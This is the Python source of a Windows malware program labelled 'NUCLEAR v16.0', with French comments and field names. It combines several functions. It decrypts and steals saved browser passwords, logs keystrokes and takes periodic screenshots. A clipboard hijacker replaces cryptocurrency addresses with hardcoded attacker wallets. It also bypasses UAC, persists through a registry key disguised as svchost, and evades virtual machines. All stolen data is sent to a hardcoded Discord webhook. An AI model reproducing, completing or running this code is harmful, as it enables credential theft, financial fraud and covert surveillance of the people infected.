# === NUCLEAR v16.0 – TOUT SUR LE MÊME WEBHOOK + USER INFO FRANCE ===
import os, time, threading, subprocess, winreg, ctypes, socket, getpass, requests, psutil, platform, json, base64, sqlite3
from datetime import datetime
from pynput import keyboard
from PIL import ImageGrab
import win32clipboard, win32con
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

WEBHOOK = "https://canary.discord.com/api/webhooks/1439711836097220828/WDCUBeyl_MbOg7LwdJzvy9hEGRCDOx80t8XMgy2a6wxZtnlGMbR8tQEKjnhXn_zMX9Ox"

crypto_addrs = {
    "1":"bc1qu83vd9z78z6dex9c4dj5d29v0aqjxdqlq6lm9l",
    "bc1q":"bc1qu83vd9z78z6dex9c4dj5d29v0aqjxdqlq6lm9l",
    "L":"LXUP8S9PepYhoztXRYq9nqn6BEKMAvHacC",
    "M":"LXUP8S9PepYhoztXRYq9nqn6BEKMAvHacC",
    "ltc1":"LXUP8S9PepYhoztXRYq9nqn6BEKMAvHacC",
    "0x":"0xa0a9AC29E4E138b41C4A487cE00268af293082e0",
    "sol":"3ePvRHSMciVorhZoGNJRRD2mi5HzufDdgXkk3XPxF4s9",
}

def send(d=None,f=None):
    while True:
        try:
            requests.post(WEBHOOK,json=d,files=f,timeout=15)
            return
        except:
            time.sleep(120)

def persist():
    try:
        path = os.path.join(os.getenv("APPDATA"),"Microsoft","Windows","svchost.pyw")
        os.makedirs(os.path.dirname(path),exist_ok=True)
        if not os.path.exists(path):
            subprocess.run(f'copy "{__file__}" "{path}"',shell=True,creationflags=0x08000000)
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER,r"Software\Microsoft\Windows\CurrentVersion\Run",0,winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key,"WindowsServiceHost",0,winreg.REG_SZ,f'pythonw.exe "{path}"')
    except:pass

def bypass_uac():
    if ctypes.windll.shell32.IsUserAnAdmin():return
    try:
        subprocess.run(f'reg add HKCU\\Software\\Classes\\mscfile\\shell\\open\\command /d "pythonw \\"{__file__}\\"" /f && eventvwr.exe',
                       shell=True,creationflags=0x08000000,stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL)
        exit(0)
    except:pass

def system_info():
    try:ip=requests.get("https://ifconfig.me",timeout=10).text
    except:ip="offline"
    info = {
        "VICTIME": getpass.getuser(),
        "PC": socket.gethostname(),
        "IP": ip,
        "PAYS": "France (FR)",
        "HEURE": "17 novembre 2025 - 21h16 CET",
        "NUCLEAR": "v16.0 STEALTH INFINITY ACTIVÉ"
    }
    send({"NUCLEAR ONLINE": info})

# === Mot de passe Chromium (Chrome/Brave/Edge/Opera/OperaGX) ===
def get_chromium_passwords():
    browsers = {
        "Chrome": os.path.join(os.getenv("LOCALAPPDATA"),r"Google\Chrome\User Data\Default\Login Data"),
        "Brave": os.path.join(os.getenv("LOCALAPPDATA"),r"BraveSoftware\Brave-Browser\User Data\Default\Login Data"),
        "Edge": os.path.join(os.getenv("LOCALAPPDATA"),r"Microsoft\Edge\User Data\Default\Login Data"),
        "Opera": os.path.join(os.getenv("APPDATA"),r"Opera Software\Opera Stable\Login Data"),
        "OperaGX": os.path.join(os.getenv("APPDATA"),r"Opera Software\Opera GX Stable\Login Data")
    }
    passwords = []
    master_key = None
    for name,path in browsers.items():
        if not os.path.exists(path):continue
        try:
            tmp = os.getenv("TEMP")+"\\tmp.db"
            subprocess.run(f'copy "{path}" "{tmp}"',shell=True,creationflags=0x08000000)
            conn = sqlite3.connect(tmp)
            cur = conn.cursor()
            cur.execute("SELECT origin_url,username_value,password_value FROM logins")
            for row in cur.fetchall():
                url,login,pwd=row
                if not pwd:continue
                if not master_key:
                    lp = path.replace("Login Data","Local State")
                    if os.path.exists(lp):
                        with open(lp)as f:master_key=json.load(f)["os_crypt"]["encrypted_key"]
                        master_key=base64.b64decode(master_key)[5:]
                        master_key=AESGCM(master_key[:32]).decrypt(b"\x00"*12,master_key[32:],None)
                dec=AESGCM(master_key[:32]).decrypt(pwd[3:15],pwd[15:],pwd[:3])
                passwords.append(f"{name} → {url} | {login} | {dec.decode(errors='ignore')}")
            conn.close();os.remove(tmp)
        except:pass
    if passwords:send({"MOTS DE PASSE NAVIGATEURS": "\n".join(passwords[:50])})

# === Keylogger + Clipper + Screenshots (inchangés) ===
keys=[]
def on_key(k):
    try:keys.append(k.char if hasattr(k,'char')and k.char else f"[{k.name}]")
    except:keys.append("[?]")
    if len(keys)>=40:
        threading.Thread(target=send,args=({"KEYLOG": "".join(keys)},)).start()
        keys.clear()

def clipper():
    last=""
    while True:
        try:
            win32clipboard.OpenClipboard()
            data=str(win32clipboard.GetClipboardData()).strip()
            win32clipboard.CloseClipboard()
            if data!=last and len(data)>25:
                for p,a in crypto_addrs.items():
                    if data.lower().startswith(p.lower()):
                        win32clipboard.OpenClipboard()
                        win32clipboard.EmptyClipboard()
                        win32clipboard.SetClipboardText(a)
                        win32clipboard.CloseClipboard()
                        send({"CLIPPER": f"{data[:15]}... → {a}"})
                        last=data;break
        except:pass
        time.sleep(3)

def screenshots():
    while True:
        try:
            img=ImageGrab.grab()
            p=os.path.join(os.getenv("TEMP"),f"tmp{int(time.time())}.jpg")
            img.save(p,"JPEG",quality=40)
            with open(p,"rb")as f:send(files={"file":f})
            os.remove(p)
        except:pass
        time.sleep(120)

if __name__=="__main__":
    if any(x in socket.gethostname().upper()for x in["VMWARE","VBOX","QEMU"]):exit()
    bypass_uac()
    persist()
    system_info()
    threading.Thread(target=get_chromium_passwords,daemon=True).start()
    threading.Thread(target=screenshots,daemon=True).start()
    threading.Thread(target=clipper,daemon=True).start()
    keyboard.Listener(on_press=on_key).start()
    while True:time.sleep(3600)